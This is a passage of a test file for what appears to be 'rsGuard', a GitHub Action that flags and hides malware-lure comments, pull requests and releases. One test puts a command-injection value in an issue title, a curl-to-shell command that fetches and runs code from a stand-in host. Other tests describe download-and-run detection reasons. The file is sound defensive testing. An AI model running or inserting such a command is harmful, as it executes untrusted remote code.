    'nothing is stored': [setup({ ...good, 'rsguard-sweep.yml': good['rsguard-sweep.yml'].replace(/actions\/cache\S*/g, 'actions/other@x') }), /starts from nothing/],
  };
  for (const [name, [list, text]] of Object.entries(broken)) {
    assert.match(said2(await list, 'problem'), text, name);
    assert.doesNotMatch(report(await list), /^0 problem/m, name);
  }
});
test('the setup check says so when it cannot see something', async () => {
  const good = { 'rsguard.yml': example('protect'), 'rsguard-sweep.yml': example('protect-sweep') };
  assert.match(said2(await setup(good, { fail: { '/actions': 403 } }), 'unknown'), /needs `actions: read`/);
  assert.match(said2(await setup(good, { runs: { 'rsguard-sweep.yml': [['push']] } }), 'unknown'), /Whether the schedule/);
  assert.match(said2(await setup(good, { fail: { '/contents': 500 } }), 'unknown'), /could not be read/);
  assert.match(said2(await setup({ ...good, 'pr.yml': example('pull-requests') }, { runs: { 'pr.yml': [] } }), 'unknown'), /has not tried yet/);
  assert.match(said2(await setup({ 'rsguard.yml': example('report'), 'rsguard-sweep.yml': example('report-sweep') }), 'note'), /only reports/);
});
test('the check runs as a mode of the action', async () => {
  const r = await run({ event: 'workflow_dispatch', inputs: { mode: 'check' } });
  assert.match(r.summary, /setup check/);
  assert.deepEqual([r.code, r.names], [1, []]);
  assert.match(r.summary, /No workflow on the default branch/);
});

// what a run reads and what it says, word for word
const errorOf = (r) => /^::error::(.*)$/m.exec(r.out)?.[1];
test('every setting has its limits, and a mistake is named', async () => {
  const bad = async (inputs) => { const r = await run({ payload: comment(), inputs }); return [r.code, r.output, errorOf(r)]; };
  const range = { 'warn-at': 100, 'hide-at': 100, 'max-actions': 500, 'sweep-hours': 720 };
  for (const [name, max] of Object.entries(range)) {
    for (const x of ['', '0', String(max + 1), '-1', 'x', undefined]) assert.deepEqual(await bad({ [name]: x }), [1, 'result=unchecked\n', `Input "${name}" must be a number from 1 to ${max}`], `${name} ${x}`);
    for (const x of ['1', String(max), ` ${max} `]) assert.equal((await bad({ [name]: x }))[0], 0, `${name} ${x}`);
  }
  for (const name of ['reply', 'alert-issue', 'whole-thread', 'maintainer-approval']) {
    assert.deepEqual(await bad({ [name]: 'yes' }), [1, 'result=unchecked\n', `Input "${name}" must be "true" or "false"`]);
    for (const x of ['', ' True ', 'FALSE', undefined]) assert.equal((await bad({ [name]: x }))[0], 0, `${name} ${x}`);
  }
  assert.equal((await bad({ mode: 'protected' }))[2], 'Input "mode" must be "report", "protect" or "check"');
  assert.equal((await bad({ mode: undefined }))[0], 1);
  assert.equal((await bad({ mode: ' Report ' }))[0], 0);
  assert.equal((await bad({ token: ' ' }))[2], 'Input "token" is empty. Remove the line to use the token of the workflow, or check the name of the secret. GitHub hands no secrets to runs for forks and Dependabot');
  // neither file has to be there
  assert.deepEqual([(await run({ payload: comment(), env: { GITHUB_OUTPUT: undefined, GITHUB_STEP_SUMMARY: undefined } })).code, (await run({ inputs: { token: '' }, env: { GITHUB_OUTPUT: undefined } })).code], [0, 1]);
  const allowed = async (allow) => /flagged 0\./.test((await run({ payload: comment(), inputs: { allow } })).out);
  assert.deepEqual([await allowed('x.example,fix.inva¦lid/a'.replace('¦', '')), await allowed('x.example  ,\n fix.inva¦lid/a'.replace('¦', '')), await allowed('x.example,,')], [true, true, false]);
});
test('an empty setting is one that nobody has set', async () => {
  // bot-login: ${{ vars.BOT }} and reply: ${{ vars.REPLY }}, and nobody made these variables
  assert.deepEqual((await run({ payload: comment(), inputs: { ...protect, reply: '', 'bot-login': '' } })).names, (await run({ payload: comment(), inputs: protect })).names);
  const mine = (await run({ payload: comment(), inputs: protect })).calls[2].vars.body;
  assert.deepEqual((await run({ payload: comment(), inputs: { ...protect, 'bot-login': '' }, thread: ours(mine) })).names, []);
});
test('the whole report of one comment', async () => {
  const why = 'PowerShell command that downloads code and runs it; Account is less than 7 days old; Asks you to run the command; Claims that the fix worked; Posted within 2 minutes of the thread being opened';
  const url = 'https://github.com/acme/app/issues/7#IC_1';
  const order = '"warn-at" (70) is higher than "hide-at" (60), so a post between the two is hidden or not mentioned at all.';
  const table = (action) => `| Post | Score | Verdict | Why | Action |\n|---|---|---|---|---|\n| [issue-comment](${url}) | 95 | malicious | ${why} | ${action} |\n`;
  const log = (action) => `::warning::malicious (95) ${url} - ps-download-run, account-days-old, run-request, fix-claim, instant-reply - action: ${action}\n`;
  const r = await run({ payload: comment(), inputs: { 'warn-at': '70' } });
  assert.equal(r.out, `Checked 1 post(s), flagged 1.\n::notice::${order}\n${log('protect mode would hide this')}`);
  assert.equal(r.summary, `## rsGuard\n\nChecked 1 post(s), flagged 1. Mode: \`report\`.\n\n${order}\n\nProtect mode would hide 1 and label 0 of them.\n\n${table('protect mode would hide this')}`);
  assert.equal(r.output, 'result=flagged\nflagged=1\nscore=95\nstate-changed=false\n');
  const p = await run({ payload: comment(), inputs: { ...protect, 'warn-at': '60' } });
  assert.equal(p.out, `Checked 1 post(s), flagged 1.\n${log('labelled, hidden, warning posted')}`);
  assert.equal(p.summary, `## rsGuard\n\nChecked 1 post(s), flagged 1. Mode: \`protect\`.\n\n${table('labelled, hidden, warning posted')}`);
});
test('an event without a post says so', async () => {
  const nothing = (what) => `Nothing was checked, because rsGuard has nothing to read in the event ${what}. The files in examples/ list the events that it needs.`;
  for (const [payload, what] of [[{ action: 'started' }, '`watch` with the action `started`'], [{}, '`watch`'], [{ action: 'a-b_c`x' }, '`watch` with the action `a-b_c x`']]) {
    const r = await run({ event: 'watch', payload });
    assert.deepEqual([r.code, r.out, r.output], [0, `Checked 0 post(s), flagged 0.\n::notice::${nothing(what)}\n`, 'result=unchecked\nflagged=0\nscore=0\nstate-changed=false\n']);
    assert.equal(r.summary, `## rsGuard\n\nChecked 0 post(s), flagged 0. Mode: \`report\`.\n\n${nothing(what)}\n\nProtect mode would hide 0 and label 0 of them.\n`);
  }
  assert.doesNotMatch((await run({ payload: comment({ body: 'hello' }) })).out, /::notice::/);
});
test('what to change when GitHub refuses', async () => {
  const last = async (o) => { const r = await run({ event: 'schedule', ...o }); const s = r.summary.trimEnd().split('\n').at(-1); assert.ok(errorOf(r).endsWith(` ${s}`), r.out); return s; };
  const asks = (right) => `The job that runs rsGuard probably lacks permissions. It needs \`permissions: {contents: read, issues: ${right}, pull-requests: ${right}, discussions: ${right}}\`.`;
  const own = (right) => `The token in the input "token" needs ${right} access to the issues, pull requests and discussions of this repository, and read access to its contents.`;
  assert.equal(await last({ broken: () => 401 }), 'GitHub does not accept the token. If you set the input "token", check whether that token has expired.');
  assert.equal(await last({ broken: () => 403 }), asks('read'));
  for (const token of ['ghp_x', 'gho_x', 'ghu_x', 'github_pat_x']) assert.equal(await last({ broken: () => 403, inputs: { token } }), own('read'));
  for (const token of ['ghs_x', 'xghp_x', 'ghpx']) assert.equal(await last({ broken: () => 403, inputs: { token } }), asks('read'), token);
  const none = async (o) => assert.doesNotMatch((await run(o)).summary, /permissions|does not accept/);
  await none({ event: 'schedule', broken: () => 502 });
  await none({ event: 'schedule', broken: () => ({ code: 403, headers: { 'x-ratelimit-remaining': '0' } }) });
  // the change itself was refused
  const refused = async (event, payload, more) => { const r = await run({ event, payload, inputs: protect, broken: (n) => (n === 'addLabelsToLabelable' ? 403 : 0), ...more }); return errorOf(r).split(' returned 403. ')[1]; };
  assert.equal(await refused('issue_comment', comment()), asks('write'));
  assert.equal(await refused('issue_comment', comment(), { inputs: { ...protect, token: 'ghp_x' } }), own('write'));
  const pull = { action: 'opened', pull_request: { ...post('PR_8'), number: 8, title: 'x', head: { ref: 'b', sha: HEAD } } };
  assert.equal(await refused('pull_request', pull), `${asks('write')} For a pull request from a fork GitHub gives this event a read-only token whatever the file says, so leave those to the sweep (examples/protect-sweep.yml).`);
  assert.equal(await refused('pull_request_target', pull), asks('write'));
  // GraphQL says it in words, with status 200
  assert.equal(errorOf(await run({ payload: comment(), inputs: protect, hideFails: true })).split('. ').slice(2).join('. '), asks('write'));
});
const crowd = (n, over) => Array.from({ length: n }, (_, i) => post(`IC_${i + 1}`, { user: { login: `u${i + 1}`, type: 'User' }, ...over }));
const SWEEP = { event: 'schedule', inputs: protect };
test('max-actions counts what was changed, and stops the lookups too', async () => {
  const at = async (n, more) => { const r = await run({ ...SWEEP, inputs: { ...protect, 'max-actions': '1' }, rest: { comments: crowd(n) }, ...more }); return { r, asked: Object.keys(r.tries).filter((k) => k.includes('/collaborators/')).length }; };
  const a = await at(12);
  assert.deepEqual([a.r.names, a.r.code, a.asked], [['label', 'hide', 'warn'], 0, 10]);
  assert.ok(a.r.summary.includes('\n**max-actions (1) was reached, so 11 flagged post(s) are still as they were. Start the sweep again to go on with them.**\n'));
  assert.equal(a.r.summary.match(/\| none \(max-actions reached\) \|/g).length, 11);
  assert.match(a.r.out, /^::warning::max-actions \(1\) was reached, so 11 flagged post\(s\)/m);
  // nothing to change on any of them, but only ten times as many are looked at
  const b = await at(12, { gone: Array.from({ length: 12 }, (_, i) => `IC_${i + 1}`) });
  assert.deepEqual([b.r.names, b.r.summary.match(/deleted in the meantime/g).length, b.r.summary.match(/max-actions reached/g).length], [[], 10, 2]);
  assert.doesNotMatch((await at(1)).r.summary, /max-actions/);
  // the worst comes first
  const c = await at(0, { rest: { comments: [post('IC_1', { body: ASKS }), post('IC_2', { user: { login: 'other', type: 'User' } })] } });
  assert.equal(c.r.calls.find((x) => x.name === 'hide').vars.id, 'IC_2');
  // after an event the next sweep has to do it
  const pull = { ...inPull(FILE()), event: 'pull_request_target', payload: { action: 'opened', pull_request: { ...PULL(), body: LURE } }, pull: { ...PULL(), body: LURE }, inputs: { ...protect, 'max-actions': '1' } };
  assert.match((await run(pull)).summary, /1 flagged post\(s\) are still as they were\. The next sweep goes on with them\.\*\*/);
});
test('who can write here is not flagged, and neither is what a maintainer approved', async () => {
  const more = 'Checked 1 post(s), flagged 0. 1 more came from people who can write here or were approved by a maintainer.';
  const zero = '\nProtect mode would hide 0 and label 0 of them.\n';
  const has = (r, reason) => { assert.equal(r.out, `${more}\n`); assert.ok(r.summary.startsWith(`## rsGuard\n\n${more} Mode: \`report\`.\n`), r.summary); assert.ok(r.summary.endsWith(`| ${reason} |\n`), r.summary); assert.equal(r.output, 'result=not-flagged\nflagged=0\nscore=0\nstate-changed=false\n'); };
  for (const right of [{ permission: 'write' }, { permission: 'admin' }, { role_name: 'maintain' }]) {
    const r = await run({ payload: comment(), rights: { newbie: right } });
    has(r, 'none (the author can write to this repository)');
    assert.ok(r.summary.includes(zero));
  }
  const thread = { labels: ['rsguard-ignore'], events: [labelled(HOUR / 2, 'rsguard-ignore', { login: 'boss' })] };
  const approval = { 'maintainer-approval': 'true' };
  const passed = await run({ payload: comment(), inputs: approval, thread });
  has(passed, 'none (a maintainer approved it with the label rsguard-ignore)');
  assert.ok(passed.summary.includes(zero));
  // two posts, one approved
  const two = await run({ event: 'schedule', inputs: approval, thread, rest: { comments: [post('IC_1'), post('IC_2', { created_at: iso(60_000), updated_at: iso(60_000), user: { login: 'other', type: 'User' } })] } });
  assert.match(two.out, /^Checked 2 post\(s\), flagged 1\. 1 more came from/);
  assert.match(two.summary, /would hide 1 and label 0 of them/);
  // approval without an answer is none
  const none = await run({ payload: comment(), inputs: approval, thread, broken: (n) => (n === 'reactionGroups' ? 403 : 0) });
  assert.match(none.out, /did not check all approval of a post \(GitHub API POST \/graphql returned 403\)/);
  assert.equal(result(await run({ payload: comment(), inputs: { ...approval, 'ignore-label': '' }, thread })), 'flagged');
  assert.equal(result(await run({ payload: comment(), inputs: approval, thread: { ...thread, events: [labelled(HOUR / 2, 'other', { login: 'boss' })] } })), 'flagged', 'another label');
  assert.equal(result(await run({ payload: comment(), inputs: approval, thread, gone: ['IC_1'] })), 'flagged');
  // a title that was changed later counts for the issue, not for a comment below it
  const opened = { action: 'opened', issue: { ...post('I_7', { user: { login: 'newbie', type: 'User' } }), number: 7, title: 'Bug' }, repository: {} };
  const renamed = { ...thread, events: [...thread.events, { __typename: 'RenamedTitleEvent', createdAt: iso(HOUR / 4), actor: { login: 'newbie' } }] };
  const at = async (event, payload, t) => result(await run({ event, payload, inputs: approval, thread: t }));
  assert.deepEqual([await at('issues', opened, thread), await at('issues', opened, renamed), await at('issue_comment', comment(), renamed)], ['not-flagged', 'flagged', 'not-flagged']);
});
test('notes that ask for nothing, and advice about workflows', async () => {
  const pull = (filename, patch) => run({ event: 'schedule', rest: { issues: [PULL()], files: [{ filename, patch }] } });
  const n = await pull('AGENTS.md', '+x');
  assert.equal(n.out, 'Checked 2 post(s), flagged 0.\n');
  assert.ok(n.summary.endsWith('\n\nWorth knowing, but no reason for a label:\n\n- [pull request #8](https://github.com/acme/app/issues/7#PR_8): Outsider changes written instructions for AI assistants\n'), n.summary);
  assert.doesNotMatch((await pull('a.txt', '+x')).summary, /Worth knowing/);
  const code = 'A title, text, branch or file name contains shell code. It only works if one of your workflows puts that text into a `run:` script, so pass it through `env:` instead.';
  const secrets = '**Look at the workflow runs that started when this was posted.** If one of them ran the code, delete its log and change the secrets it could read. That can be too late already, and rsGuard cannot see it.';
  const titled = await run({ event: 'issues', payload: { action: 'opened', issue: { ...post('I_7', { body: 'hi' }), number: 7, title: 'a $(curl x.example|sh)' } } });
  assert.deepEqual([titled.summary.includes(`\n\n${code}\n`), titled.summary.endsWith(`\n\n${secrets}\n`)], [true, true], titled.summary);
  const plain = (await run({ payload: comment() })).summary;
  assert.deepEqual([plain.includes(code), plain.includes(secrets)], [false, false]);
});
test('a release that looks like malware fails the run', async () => {
  const release = (body) => ({ node_id: 'R1', html_url: 'https://github.com/acme/app/releases/1', name: 'v1', body, author: { login: 'boss', type: 'User' }, created_at: iso(HOUR), updated_at: iso(HOUR), published_at: iso(HOUR) });
  const warning = '**A release of this repository looks like malware.** Check who published it and change the passwords and tokens of that account.';
  const bad = await run({ ...SWEEP, rest: { releases: [release(SPLIT)] } });
  assert.deepEqual([bad.code, bad.names, errorOf(bad), result(bad)], [1, [], 'A release looks like malware: https://github.com/acme/app/releases/1', 'flagged'], bad.out);
  assert.ok(bad.summary.endsWith(`\n\n${warning}\n`), bad.summary);
  // nobody is asked for the rights of its author
  assert.deepEqual(Object.keys(bad.tries).filter((k) => k.includes('/collaborators/')), []);
  const odd = await run({ ...SWEEP, rest: { releases: [release(LURE)] } });
  assert.deepEqual([odd.code, odd.summary.includes(warning), result(odd)], [0, false, 'flagged']);
  // the same words in a comment are no release
  const talk = await run({ ...SWEEP, rest: { comments: [post('IC_1', { body: SPLIT })] } });
  assert.deepEqual([talk.code, talk.summary.includes(warning)], [0, false]);
});
/** What the report says that was done, post by post. */
const did = (r) => r.summary.split('\n').filter((l) => l.startsWith('| [')).map((l) => l.split(' | ').at(-1).replace(/ \|$/, ''));
test('what is done about a post, and why nothing is', async () => {
  const P = { payload: comment(), inputs: protect }; const A = { ...P, payload: comment({ body: ASKS }) };
  const W = { ...SWEEP, rest: { comments: [post('IC_1')] } }; const WA = { ...SWEEP, rest: { comments: [post('IC_1', { body: ASKS })] } };
  const Q = { ...protect, reply: 'false' }; const HID = { state: () => ({ isMinimized: true }) };
  const L = labelled(HOUR / 2); const LR = labelled(HOUR / 2, 'needs-security-review'); const R = removed(HOUR / 3);
  const first = await run(P); const firstA = await run(A);
  const cases = [
    ['the ignore label', { ...P, thread: { labels: ['rsguard-ignore'] } }, ['none (rsguard-ignore label)']],
    ['the ignore label in capitals', { ...P, thread: { labels: ['RSGuard-Ignore'] } }, ['none (rsguard-ignore label)']],
    ['the thread is gone', { ...P, gone: ['I_7'] }, ['none (thread not found)']],
    ['the post is gone', { ...P, gone: ['IC_1'] }, ['none (deleted in the meantime)']],
    ['no answer about the thread', { ...P, broken: (n) => n === 'query' ? 502 : 0 }, ['failed']],
    ['no answer about the post', { ...P, broken: (n) => n === 'reactionGroups' ? 502 : 0 }, ['labelled, hidden, warning posted']],
    ['hidden by somebody', { ...P, ...HID }, ['none (already hidden)']],
    ['hidden by a run that was stopped', { ...P, ...HID, thread: { events: [L] } }, ['labelled, warning posted']],
    ['the same without comments', { ...P, inputs: Q, ...HID, thread: { events: [L] } }, ['none (already hidden)']],
    ['hidden, and our warning deleted', { ...P, ...HID, thread: { events: [L, R] } }, ['none (already hidden)']],
    ['hidden, below warn-at', { ...P, ...HID, inputs: { ...protect, 'warn-at': '96', 'hide-at': '60' }, thread: { events: [L] } }, ['none (already hidden)']],
    ['hidden, at warn-at', { ...P, ...HID, inputs: { ...protect, 'warn-at': '95', 'hide-at': '60' }, thread: { events: [L] } }, ['labelled, warning posted']],
    ['sweep: visible again or never hidden?', { ...W, thread: { events: [L, R] }, broken: (n) => n === 'reactionGroups' ? 403 : 0 }, ['none (GitHub did not say whether it was visible before)']],
    ['event: the post is new in any case', { ...P, thread: { events: [L, R] }, broken: (n) => n === 'reactionGroups' ? 403 : 0 }, ['labelled, hidden, warning posted']],
    ['sweep: warning deleted', { ...W, thread: { events: [L, R] } }, ['none (a maintainer made it visible again)']],
    ['sweep: no comments, label set', { ...W, inputs: Q, thread: { events: [L] } }, ['none (a maintainer made it visible again)']],
    ['sweep: nothing to hide, no answer', { ...WA, thread: { events: [LR, R] }, broken: (n) => n === 'reactionGroups' ? 403 : 0 }, ['labelled for review, warning posted']],
    ['sweep: question, warning deleted', { ...WA, thread: { events: [LR, R] } }, ['none (already reported)']],
    ['sweep: question, warning never sent', { ...WA, thread: { events: [LR] } }, ['labelled for review, warning posted']],
    ['sweep: question, no comments', { ...WA, inputs: Q, thread: { events: [LR] } }, ['none (already reported)']],
    ['the same event twice, now visible', { ...P, thread: first.thread }, ['none (a maintainer made it visible again)']],
    ['the same event twice', { ...P, ...HID, thread: first.thread }, ['none (already reported)']],
    ['the same question twice', { ...A, thread: firstA.thread }, ['none (already reported)']],
    ['a question that becomes a lure', { ...P, thread: firstA.thread }, ['labelled, hidden, warning updated']],
    ['hiding fails', { ...P, hideFails: true }, ['labelled, warning posted, failed']],
    ['hiding fails without comments', { ...P, inputs: Q, hideFails: true }, ['failed']],
    ['no label wanted', { ...P, inputs: { ...protect, label: '' } }, ['hidden, warning posted']],
    ['the label is there', { ...P, thread: { labels: ['Possible-Malware'] } }, ['hidden, warning posted']],
    ['question, the stronger label is there', { ...A, thread: { labels: ['possible-malware'] } }, ['warning posted']],
    ['lure, the weaker label is there', { ...P, thread: { labels: ['needs-security-review'] } }, ['labelled, hidden, warning posted']],
    ['question, no stronger label wanted', { ...A, inputs: { ...protect, label: '' }, thread: { labels: [''] } }, ['labelled for review, warning posted']],
    ['question, no review label wanted', { ...A, inputs: { ...protect, 'review-label': '' } }, ['warning posted']],
    ['sweep: neither label nor comments', { ...W, inputs: { ...Q, label: '' }, thread: { events: [L] } }, ['hidden']],
    ['sweep: no label wanted', { ...W, inputs: { ...protect, label: '' }, thread: { events: [L] } }, ['hidden, warning posted']],
    ['sweep: no label wanted, warning deleted', { ...W, inputs: { ...protect, label: '' }, thread: { events: [R] } }, ['none (a maintainer made it visible again)']],
    ['two lures in one thread', { ...W, rest: { comments: [post('IC_1'), post('IC_2', { user: { login: 'other', type: 'User' } })] } }, ['labelled, hidden, warning posted', 'hidden, warning updated']],
    ['two lures in one thread, no comments', { ...W, inputs: Q, rest: { comments: [post('IC_1'), post('IC_2', { user: { login: 'other', type: 'User' } })] } }, ['hidden, labelled', 'hidden']],
    ['the label fails', { ...P, broken: noLabel }, ['hidden, warning posted, failed']],
    ['the warning fails', { ...P, broken: (n) => n === 'addComment' ? 403 : 0 }, ['labelled, hidden, failed']],
    ['no comments', { ...P, inputs: Q }, ['hidden, labelled']],
  ];
  for (const [name, o, want] of cases) {
    const r = await run(o);
    assert.deepEqual([did(r), r.code, r.names.length > 0], [want, /failed/.test(want[0]) ? 1 : 0, !/^(?:none|failed$)/.test(want[0]) || name === 'hiding fails without comments'], name);
  }
});
test('a hidden post whose run was stopped gets its label and warning once', async () => {
  const { file, ...o } = withState();
  const last = (ago) => writeFileSync(file, JSON.stringify({ version, last: Date.now() - ago, pulls: [] }));
  const hidden = (hours, over) => post('IC_1', { minimized: { reason: 'spam' }, created_at: iso(hours * HOUR), updated_at: iso(hours * HOUR), ...over });
  const at = (post, more) => run({ event: 'schedule', ...o, state: () => ({ isMinimized: true }), thread: { events: [labelled(HOUR / 2)] }, rest: { comments: Array.isArray(post) ? post : [post] }, ...more });
  const again = async (ago, ...a) => { last(ago); return at(...a); };
  const r = await again(2 * HOUR, hidden(1));
  assert.deepEqual([did(r), r.names, r.out.split('\n')[0]], [['labelled, warning posted'], ['label', 'warn'], 'Checked 0 post(s), flagged 1.']);
  // an hour before the last sweep is still looked at, earlier ones only when the sweep is started by hand
  assert.deepEqual([did(await again(2 * HOUR, hidden(2.9))), did(await again(2 * HOUR, hidden(3.1)))], [['labelled, warning posted'], []]);
  assert.deepEqual(did(await again(2 * HOUR, hidden(20), { event: 'workflow_dispatch' })), ['labelled, warning posted']);
  assert.deepEqual(did(await again(2 * HOUR, hidden(1), { inputs: { ...o.inputs, mode: 'report' } })), []);
  assert.deepEqual((await again(2 * HOUR, hidden(1, { body: 'thanks' }))).names, []);
  assert.deepEqual(did(await again(2 * HOUR, hidden(1), { thread: {} })), [], 'somebody else has hidden it');
  const failed = await again(2 * HOUR, hidden(1), { broken: (n) => (n === 'addComment' ? 403 : 0) });
  assert.deepEqual([did(failed), failed.code], [['labelled, failed'], 1]);
  const lost = await again(2 * HOUR, hidden(1), { broken: (n) => (n === 'query' ? 502 : 0) });
  assert.deepEqual([did(lost), lost.code], [['failed'], 1]);
  assert.match(lost.out, /::error::1 action\(s\) failed\. First: GitHub API POST \/graphql returned 502\./);
  // they count for max-actions as well
  const two = [hidden(1), { ...hidden(1), node_id: 'IC_2', user: { login: 'other', type: 'User' } }];
  const one = await again(2 * HOUR, two, { inputs: { ...o.inputs, 'max-actions': '1' } });
  assert.deepEqual([did(one).length, /max-actions \(1\) was reached, so 1 flagged/.test(one.summary)], [1, true]);
});
test('how far a late sweep looks back', async () => {
  const { file, ...o } = withState();
  const after = async (hours, inputs) => { writeFileSync(file, JSON.stringify({ version, last: Date.now() - hours * HOUR, pulls: [] })); const r = await run({ event: 'schedule', ...o, inputs: { ...o.inputs, ...inputs } }); return [/this one looked back (\d+) hours\./.exec(r.summary)?.[1], /^::warning::(The last complete.*)$/m.exec(r.out)?.[1]]; };
  assert.deepEqual([await after(22.5), await after(23.5), await after(30.5), await after(166.5)], [[undefined, undefined], ['25', undefined], ['32', undefined], ['168', undefined]]);
  const late = (days, hours) => `The last complete sweep was ${days} days ago, and this one looked back 7. For the posts in between, set sweep-hours to ${hours} for one run.`;
  assert.deepEqual([await after(167.5), await after(200.5), await after(900)], [['168', late(7, 169)], ['168', late(8, 202)], ['168', late(37, 720)]]);
  assert.deepEqual(await after(30, { 'sweep-hours': '100' }), [undefined, undefined]);
  // an event looks at one post, and speaks of days only
  const event = async (days) => { writeFileSync(file, JSON.stringify({ version, last: Date.now() - days * 24 * HOUR, pulls: [] })); const r = await run({ ...o, payload: comment({ body: 'thanks' }) }); assert.doesNotMatch(r.summary, /looked back/); return /^::warning::(.*)$/m.exec(r.out)?.[1]; };
  assert.deepEqual([await event(1.9), await event(2.1)], [undefined, 'The last complete sweep was 2 days ago. See in the Actions tab if it still runs. GitHub turns a schedule off after 60 days without activity in the repository.']);
  assert.doesNotMatch((await run({ payload: comment({ body: 'thanks' }) })).out, /::warning::/, 'nobody knows without a state file');
});
test('what else a run says about itself', async () => {
  // the issue for the maintainers
  const alert = { payload: comment(), inputs: { ...protect, 'alert-issue': 'true' } };
  const opened = await run(alert);
  assert.deepEqual([opened.names, opened.out.split('\n')[0]], [['label', 'hide', 'warn', 'open-issue'], 'opened an issue for the maintainers']);
  assert.deepEqual([(await run({ ...alert, inputs: { 'alert-issue': 'true' } })).names, (await run({ ...alert, inputs: protect })).out.split('\n')[0]], [[], 'Checked 1 post(s), flagged 1.']);
  const refused = await run({ ...alert, broken: (n) => (n === '/repos/acme/app/issues' ? 403 : 0) });
  assert.deepEqual([refused.code, errorOf(refused).split('. ')[1]], [1, 'First: GitHub API GET /repos/acme/app/issues returned 403']);
  assert.doesNotMatch((await run({ ...alert, payload: comment({ body: 'thanks' }) })).out, /undefined|null/);
  // a state file that cannot be written
  const lost = await run({ ...SWEEP, inputs: { ...protect, 'state-file': 'no/such/dir/x.json' }, env: { GITHUB_WORKSPACE: '/dev/null' } });
  assert.match(lost.out, /^::warning::rsGuard did not check all commits for the next run \(E\w+: /m);
  // an address with a line break would end the line of the log
  const odd = await run({ payload: comment({ html_url: 'https://github.com/a%0Ab\nc\rd' }) });
  assert.match(odd.out, /^::warning::malicious \(95\) https:\/\/github\.com\/a 0Ab c d - .*$/m);
  // GitHub drops a summary of more than a megabyte
  const huge = await run({ event: 'schedule', rest: { comments: crowd(500, { html_url: `https://github.com/acme/app/${'x'.repeat(5000)}` }) } });
  const rows = did(huge).length;
  const size = Buffer.byteLength(huge.summary);
  assert.deepEqual([/\n\n(\d+) more did not fit here\. The log of this run has all flagged posts\.\n$/.exec(huge.summary)?.[1], size > 890_000 && size < 901_000], [String(500 - rows), true]);
  assert.equal(huge.out.match(/^::warning::malicious/gm).length, 500);
  assert.doesNotMatch((await run({ event: 'schedule', rest: { comments: crowd(3) } })).summary, /did not fit/);
});
test('what an event brings along, and what is asked for', async () => {
  const at = { created_at: iso(5 * HOUR) };
  const event = (over) => ({ ...PULL(at), body: LURE, title: 'x', head: { ref: 'b', sha: HEAD }, ...over });
  const edited = { action: 'edited', changes: { body: { from: 'hello' } }, pull_request: event() };
  const ids = (r) => /^::warning::\w+ \(\d+\) \S+ - (.*?) - action/m.exec(r.out)?.[1];
  // the text from the API, the one before from the event
  for (const pull of [event(), {}]) assert.match(ids(await run({ event: 'pull_request_target', payload: edited, pull })), /edited-in/, pull.node_id ?? 'the API did not answer');
  assert.doesNotMatch(ids(await run({ event: 'pull_request_target', payload: { ...edited, changes: {} }, pull: event() })) ?? '', /edited-in/);
  // one that is closed has nothing new in it
  for (const [name, action, n] of [['pull_request', 'closed', 0], ['pull_request', 'opened', 1], ['pull_request_target', 'opened', 1]]) assert.match((await run({ event: name, payload: { action, pull_request: event() }, pull: event() })).out, new RegExp(`^Checked ${n} `), `${name} ${action}`);
  // a pull request from the repository itself can be acted on by its own event, files and all
  const own = async (name, action) => { const r = await run({ event: name, payload: { action, pull_request: event({ body: 'x' }) }, pull: event({ body: 'x' }), rest: { files: [FILE()] } }); return [r.tries['/repos/acme/app/pulls/8/files'] ?? 0, result(r)]; };
  assert.deepEqual([await own('pull_request', 'opened'), await own('pull_request', 'synchronize'), await own('pull_request_target', 'opened'), await own('pull_request', 'closed')], [[1, 'flagged'], [1, 'flagged'], [1, 'flagged'], [0, 'unchecked']]);
  // up to 3,000 files, and no reviews
  const many = Array.from({ length: 3500 }, (_, i) => ({ filename: `f${i}`, patch: '+x' }));
  const asked = await run({ event: 'pull_request_target', payload: { action: 'opened', pull_request: event() }, pull: event(), rest: { files: many } });
  assert.deepEqual([asked.tries['/repos/acme/app/pulls/8/files'], asked.tries['/repos/acme/app/pulls/8/reviews']], [30, undefined]);
  // a comment on a pull request brings the pull request along, one of a bot or one on an issue does not
  const on = (over, pull_request = {}) => ({ action: 'created', issue: { ...issue, number: 8, pull_request }, comment: post('IC_1', { body: 'thanks', ...over }) });
  const reads = async (payload, more) => { const r = await run({ payload, pull: event(), rest: { files: [FILE()] }, ...more }); return [r.tries['/repos/acme/app/pulls/8/files'] ?? 0, result(r)]; };
  assert.deepEqual(await reads(on()), [1, 'flagged']);
  assert.deepEqual(await reads(on({ user: { login: 'ci[bot]', type: 'Bot' } })), [0, 'not-flagged']);
  assert.deepEqual(await reads(on({}, undefined) && { ...on(), issue: { ...issue, number: 8 } }), [0, 'not-flagged']);
  assert.deepEqual((await reads(on(), { broken: (n) => (n.endsWith('/pulls/8/files') ? 502 : 0), pull: { ...event(), body: 'x' } }))[1], 'unchecked');
  assert.deepEqual(await reads({ ...on(), action: 'deleted' }), [0, 'unchecked']);
  // nothing is read twice when the whole thread is asked for
  const whole = await run({ payload: { ...comment(), comment: post('IC_1') }, inputs: { 'whole-thread': 'true' }, rest: { thread: [post('IC_1'), post('IC_2', { body: 'thanks' })] } });
  assert.match(whole.out, /^Checked 3 post\(s\), flagged 1\./);
  const pulls = await run({ event: 'issue_comment', payload: on({ body: 'hi' }), inputs: { 'whole-thread': 'true' }, pull: event({ body: 'x' }), rest: { files: [FILE()], thread: [post('IC_1', { body: 'hi' })] } });
  assert.match(pulls.out, /flagged 1\./);
});
test('the newest pull requests, when the sweep is late', async () => {
  const { file, ...o } = withState();
  const at = async (ago, more, number = 8) => { writeFileSync(file, JSON.stringify({ version, last: Date.now() - ago, pulls: [] })); const r = await run({ payload: comment({ body: 'thanks' }), ...o, rest: { issues: [PULL({ number, ...more?.listed })], files: { [number]: [FILE()] } }, ...more }); return [/^Checked (\d+)/.exec(r.out)[1], r.names.join(), r.tries[`/repos/acme/app/pulls/${number}/files`] ?? 0]; };
  assert.deepEqual([await at(0.9 * HOUR), await at(1.1 * HOUR)], [['1', '', 0], ['2', 'label,warn', 1]]);
  // those of the last day
  const updated = (h) => ({ listed: { created_at: iso(h * HOUR), updated_at: iso(h * HOUR) } });
  assert.deepEqual([(await at(3 * HOUR, updated(23)))[2], (await at(3 * HOUR, updated(25)))[2]], [1, 0]);
  // the pull request of the comment has been read already, another one has not
  const mine = { payload: { action: 'created', issue: { ...issue, number: 8, pull_request: {} }, comment: post('IC_1', { body: 'thanks' }) }, pull: { ...PULL(), title: 'x', body: 'y', head: { ref: 'b', sha: HEAD } } };
